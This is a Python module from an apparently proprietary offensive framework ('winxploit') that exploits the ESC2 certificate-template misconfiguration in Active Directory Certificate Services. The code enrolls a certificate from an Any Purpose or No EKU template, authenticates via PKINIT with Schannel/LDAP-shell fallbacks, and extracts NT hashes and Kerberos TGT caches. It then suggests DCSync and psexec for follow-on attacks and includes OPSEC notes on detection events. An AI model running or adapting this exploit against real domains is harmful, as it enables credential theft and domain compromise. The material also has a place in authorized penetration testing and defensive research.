"""
winxploit.modules.ad.adcs.esc2 - ESC2: Any Purpose / No EKU Templates
=======================================================================

Exploits **ESC2** -- a misconfigured certificate template with either
the *Any Purpose* EKU (OID 2.5.29.37.0) or *no EKU at all*.  Both
conditions allow the resulting certificate to be used for any purpose,
including client authentication, which enables domain impersonation.

**Vulnerability conditions** (any of the following):

1. The template has the *Any Purpose* EKU (2.5.29.37.0).
2. The template has *no EKUs defined* (subordinate CA-style).
3. The template has no EKU restrictions and allows enrollment.

When a template has no EKU restrictions, the certificate can be used
for client authentication, code signing, or any other purpose.

**Attack flow**:

1. Verify the template has Any Purpose or no EKU.
2. Request a certificate using the vulnerable template.
3. If the template also allows enrollee-supplied SAN (like ESC1), specify
   the target UPN directly.  Otherwise, use the certificate as-is for
   the enrolling user (or chain with ESC3).
4. Use the certificate for PKINIT to obtain TGT and NT hash.

**OPSEC Considerations**:

- Standard certificate enrollment event (Event ID 4887).
- No SAN manipulation required if the attacker already has a high-priv
  account -- the certificate can authenticate as the enrolling identity.
- OPSEC rating: MEDIUM.

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    CredentialInfo,
    ModuleResult,
)
from winxploit.modules.ad.adcs.certipy_wrapper import CertipyWrapper
from winxploit.utils.locale import sanitize_command_arg


class ESC2Module(BaseModule):
    """Exploit ESC2: abuse Any Purpose or No EKU certificate templates
    to obtain authentication certificates.

    Typical usage::

        use ad/adcs/esc2
        set RHOST 10.0.0.1
        set DOMAIN corp.local
        set USERNAME lowpriv
        set PASSWORD Summer2024!
        set CA_NAME corp-CA
        set TEMPLATE_NAME SubCA
        run
    """

    # -- Module metadata ----------------------------------------------------

    name = "ad/adcs/esc2"
    description = (
        "ESC2 -- abuse Any Purpose EKU or No EKU templates for "
        "authentication certificate issuance"
    )
    authors = [
        "Will Schroeder (Certified Pre-Owned)",
        "Lee Christensen (Certified Pre-Owned)",
        "Oliver Lyak (Certipy)",
        "Hackchive Labs",
    ]
    references = [
        "https://posts.specterops.io/certified-pre-owned-d95910965cd2",
        "https://github.com/ly4k/Certipy",
        "https://attack.mitre.org/techniques/T1649/",
    ]
    mitre_attack = ["T1649"]
    target_os = ["Windows"]
    required_privileges: list[str] = []
    required_access = RequiredAccess.NONE
    opsec_rating = OpsecRating.MEDIUM
    opsec_artifacts = [
        "Certificate enrollment event (Event ID 4887) on the CA",
        "PKINIT Kerberos authentication events (4768, 4769)",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = False

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="RHOST",
            description="Target Domain Controller IP or hostname",
            option_type=OptionType.ADDRESS,
            required=True,
        )
        self.register_option(
            name="DOMAIN",
            description="Target Active Directory domain (e.g. corp.local)",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="USERNAME",
            description="Domain username for authentication",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="PASSWORD",
            description="Password for authentication",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="NTLM_HASH",
            description="NTLM hash for pass-the-hash (LM:NT or NT only)",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="CA_NAME",
            description="Certificate Authority name",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="TEMPLATE_NAME",
            description="Vulnerable certificate template name",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="TARGET_USER",
            description="Target user UPN if enrollee supplies subject (optional)",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="LDAP_SCHEME",
            description="LDAP scheme for Certipy",
            option_type=OptionType.ENUM,
            required=True,
            default="ldaps",
            choices=["ldap", "ldaps"],
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Verify that the template is vulnerable to ESC2."""
        wrapper = self._build_wrapper()

        try:
            find_result = await wrapper.find(
                session,
                vulnerable=True,
                json_output=True,
                stdout_output=True,
                scheme=self.get_option("LDAP_SCHEME"),
            )

            template_name = self.get_option("TEMPLATE_NAME")
            for tpl in find_result.vulnerable_templates:
                if tpl.template_name.lower() == template_name.lower():
                    is_esc2 = any("ESC2" in v.upper() for v in tpl.vulnerabilities)
                    if is_esc2:
                        return CheckResult.likely_vulnerable(
                            confidence=0.95,
                            details=(
                                f"Template '{template_name}' is vulnerable to ESC2: "
                                f"Any Purpose EKU or No EKU defined"
                            ),
                        )
                    if tpl.any_purpose or not tpl.extended_key_usage:
                        return CheckResult.likely_vulnerable(
                            confidence=0.85,
                            details=(
                                f"Template '{template_name}' has Any Purpose or "
                                f"No EKU (likely ESC2)"
                            ),
                        )

            return CheckResult.not_vulnerable(
                details=f"Template '{template_name}' is not vulnerable to ESC2",
            )
        except Exception as exc:
            return CheckResult(
                vulnerable=False,
                confidence=0.0,
                details=f"Check failed: {exc}",
            )

    async def run(self, session: Any) -> ModuleResult:
        """Exploit ESC2 to obtain an authentication certificate."""
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        credentials: list[CredentialInfo] = []
        artifacts: list[Artifact] = []

        ca_name = self.get_option("CA_NAME")
        template_name = self.get_option("TEMPLATE_NAME")
        target_user = self.get_option("TARGET_USER")
        domain = self.get_option("DOMAIN")
        username = self.get_option("USERNAME")
        scheme = self.get_option("LDAP_SCHEME")

        output_lines.append("=" * 72)
        output_lines.append("  ESC2 -- Any Purpose / No EKU Exploitation")
        output_lines.append("=" * 72)
        output_lines.append("")
        output_lines.append(f"  Target DC:     {self.get_option('RHOST')}")
        output_lines.append(f"  Domain:        {domain}")
        output_lines.append(f"  CA:            {ca_name}")
        output_lines.append(f"  Template:      {template_name}")
        output_lines.append(
            f"  Target user:   {target_user or '(enrolling user)'}"
        )
        output_lines.append("")

        wrapper = self._build_wrapper()

        try:
            # ------------------------------------------------------------------
            # Step 1: Request certificate
            # ------------------------------------------------------------------
            output_lines.append("[*] Step 1: Requesting certificate from vulnerable template ...")

            req_kwargs: dict[str, Any] = {
                "ca": ca_name,
                "template": template_name,
                "scheme": scheme,
            }
            if target_user:
                req_kwargs["upn"] = target_user

            req_result = await wrapper.req(session, **req_kwargs)

            if req_result.errors:
                for err in req_result.errors:
                    output_lines.append(f"[!] {err}")

            if not req_result.success:
                return ModuleResult.failure(
                    error=f"Certificate request failed: {'; '.join(req_result.errors) or 'Unknown'}",
                    output="\n".join(output_lines),
                )

            output_lines.append("[+] Certificate obtained successfully!")
            if req_result.pfx_path:
                output_lines.append(f"[+]   PFX file: {req_result.pfx_path}")
                artifacts.append(Artifact(
                    artifact_type=ArtifactType.FILE,
                    path=req_result.pfx_path,
                    action=ArtifactAction.CREATED,
                    description="ESC2 Any Purpose/No EKU certificate",
                ))
            output_lines.append("")

            # ------------------------------------------------------------------
            # Step 2: Validate certificate before authentication
            # ------------------------------------------------------------------
            output_lines.append("[*] Step 2: Validating obtained certificate ...")

            if not req_result.pfx_path:
                return ModuleResult.failure(
                    error="Certificate issued but PFX path unknown",
                    output="\n".join(output_lines),
                )

            pfx_check = CertipyWrapper.validate_pfx(req_result.pfx_path)
            if pfx_check.errors:
                for err in pfx_check.errors:
                    output_lines.append(f"[!] PFX validation: {err}")
            if pfx_check.key_size:
                output_lines.append(
                    f"[*]   Key: {pfx_check.key_type} {pfx_check.key_size} bits"
                )
            if pfx_check.expired:
                output_lines.append("[!] WARNING: Certificate is expired")
            if pfx_check.weak_key:
                output_lines.append(
                    f"[!] WARNING: Key size {pfx_check.key_size} bits is below 2048"
                )
            output_lines.append("")

            # ------------------------------------------------------------------
            # Step 3: Authenticate with certificate
            # ------------------------------------------------------------------
            output_lines.append("[*] Step 3: Authenticating with certificate via PKINIT ...")

            auth_result = await wrapper.auth(
                session,
                pfx=req_result.pfx_path,
                domain=domain,
                dc_ip=self.get_option("RHOST"),
            )

            if auth_result.success:
                output_lines.append("[+] PKINIT authentication successful!")
                if auth_result.nt_hash:
                    output_lines.append(f"[+]   NT hash: {auth_result.nt_hash}")
                    credentials.append(CredentialInfo(
                        cred_type="ntlm_hash",
                        domain=domain,
                        username=auth_result.username or target_user or username,
                        value=auth_result.nt_hash,
                        source=f"ESC2 PKINIT via template '{template_name}'",
                    ))
                if auth_result.ccache_path:
                    output_lines.append(f"[+]   ccache: {auth_result.ccache_path}")
                    artifacts.append(Artifact(
                        artifact_type=ArtifactType.FILE,
                        path=auth_result.ccache_path,
                        action=ArtifactAction.CREATED,
                        description="Kerberos TGT ccache",
                    ))
            else:
                output_lines.append(
                    "[-] PKINIT authentication failed -- attempting fallback ..."
                )
                # Try Schannel / LDAP shell fallback
                fallback_result = await wrapper._try_schannel_auth(
                    session, req_result.pfx_path, auth_result
                )
                if not fallback_result.success:
                    fallback_result = await wrapper._try_ldap_shell_auth(
                        session, req_result.pfx_path, fallback_result
                    )
                if fallback_result.success:
                    output_lines.append("[+] Fallback authentication succeeded!")
                    auth_result = fallback_result
                    if auth_result.nt_hash:
                        output_lines.append(f"[+]   NT hash: {auth_result.nt_hash}")
                        credentials.append(CredentialInfo(
                            cred_type="ntlm_hash",
                            domain=domain,
                            username=auth_result.username or target_user or username,
                            value=auth_result.nt_hash,
                            source=f"ESC2 Schannel/LDAP fallback via '{template_name}'",
                        ))
                else:
                    output_lines.append("[-] All authentication methods failed")
                    if auth_result.errors:
                        for err in auth_result.errors:
                            output_lines.append(f"[!] {err}")

            # Summary
            output_lines.append("")
            output_lines.append("=" * 72)
            output_lines.append("  ESC2 RESULTS")
            output_lines.append("=" * 72)
            output_lines.append("  Certificate obtained: Yes")
            output_lines.append(
                f"  PKINIT auth:          {'Success' if auth_result.success else 'Failed'}"
            )
            if auth_result.nt_hash:
                output_lines.append(f"  NT hash:              {auth_result.nt_hash}")
            output_lines.append("=" * 72)

        except Exception as exc:
            return ModuleResult.failure(
                error=f"ESC2 exploitation failed: {exc}",
                output="\n".join(output_lines),
            )

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "esc_variant": "ESC2",
                "ca_name": ca_name,
                "template_name": template_name,
                "target_user": target_user or username,
                "certificate_obtained": req_result.success,
                "pfx_path": req_result.pfx_path,
                "pkinit_success": auth_result.success,
                "nt_hash": auth_result.nt_hash,
            },
            credentials_found=credentials,
            artifacts_created=artifacts,
            mitre_techniques_used=["T1649"],
            next_recommended=[
                "credential/kerberos/dcsync",
                "lateral/psexec",
            ],
            start_time=start_time,
            end_time=end_time,
        )

    def _build_wrapper(self) -> CertipyWrapper:
        """Construct a CertipyWrapper with input validation."""
        target = self.get_option("RHOST")
        domain = self.get_option("DOMAIN")
        username = self.get_option("USERNAME")
        password = self.get_option("PASSWORD")
        ntlm_hash = self.get_option("NTLM_HASH")

        sanitize_command_arg(target)
        sanitize_command_arg(domain)
        sanitize_command_arg(username)
        if password:
            sanitize_command_arg(password)
        if ntlm_hash:
            sanitize_command_arg(ntlm_hash)

        return CertipyWrapper(
            target=target,
            domain=domain,
            username=username,
            password=password,
            ntlm_hash=ntlm_hash,
        )
